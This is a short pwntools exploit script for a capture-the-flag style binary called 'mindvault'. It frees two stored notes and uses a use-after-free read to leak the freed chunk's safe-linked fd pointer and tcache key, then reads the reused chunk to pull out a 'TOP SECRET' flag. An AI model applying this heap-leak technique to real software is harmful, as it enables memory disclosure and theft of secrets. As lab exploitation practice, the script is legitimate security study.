#!/usr/bin/env python3
"""
Diagnose Task 2 heap layout by leaking the freed chunk's fd.
Prints where the secret chunk lands relative to the freed note B.
"""
from pwn import *
import re

context.log_level = "info"

def menu(p): p.recvuntil(b"> ")
def store(p,c):
    menu(p); p.sendline(b"1"); p.recvuntil(b"content: "); p.sendline(c)
    p.recvuntil(b"Stored as memory ")
    idx = int(p.recvuntil(b".", drop=True))
    return idx
def show(p,i):
    menu(p); p.sendline(b"2"); p.recvuntil(b"index: "); p.sendline(str(i).encode())
    # read exactly the up-to-512 byte dump (binary, may contain newlines)
    return p.recvn(512)
def forget(p,i):
    menu(p); p.sendline(b"3"); p.recvuntil(b"index: "); p.sendline(str(i).encode())
    p.recvline()
def infer(p):
    menu(p); p.sendline(b"4"); p.recvline()

p = process("./mindvault")

store(p, b"MARKER00")
store(p, b"MARKER11")

forget(p, 0)
forget(p, 1)

# Read freed chunk B (index 1). First 8 bytes = B's fd (safe-linked) = addr of A.
data = show(p, 1)
print("== show(1) on freed B ==")
print("first 24 hex:", data[:24].hex())
print("B.fd u64   :", hex(u64(data[:8].ljust(8, b"\x00"))))
print("B.key      :", data[8:16].hex())

# Attack order: infer() then show(1)
infer(p)
data2 = show(p, 1)
print("\n== After infer(), show(1) ==")
print("len(data2) =", len(data2))
i = data2.find(b"TOP SECRET:")
print("TOP SECRET index:", i)
if i >= 0:
    print("FLAG:", data2[i:i+100].decode(errors="replace"))
else:
    runs = re.findall(rb"[ -~]{6,}", data2)
    print("printable runs:", [r.decode(errors='replace') for r in runs])
    print("raw tail hex:", data2[-64:].hex())

p.close()